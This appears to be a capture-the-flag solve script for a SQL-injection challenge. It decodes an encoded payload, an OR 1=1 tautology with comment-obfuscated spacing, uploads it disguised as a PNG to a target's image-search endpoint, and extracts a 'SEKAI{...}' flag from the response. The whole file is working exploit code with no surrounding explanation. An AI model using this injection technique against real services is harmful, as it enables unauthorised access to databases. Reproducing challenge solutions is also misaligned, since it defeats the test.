#!/usr/bin/env python3
import base64
import re
import sys

import requests

url = sys.argv[1].rstrip("/")
payload = base64.a85decode(b"/**/\\\\\\\\\\\\'/**/OR/**/1=1/**/--/**//")
response = requests.post(
    url + "/image-search",
    files={"image-query": ("probe.png", payload, "image/png")},
    timeout=20,
)
response.raise_for_status()
match = re.search(r"SEKAI\{[0-9a-f]{32}\}", response.text)
assert match, "SQL injection did not return a fresh flag"
print(match.group(0))
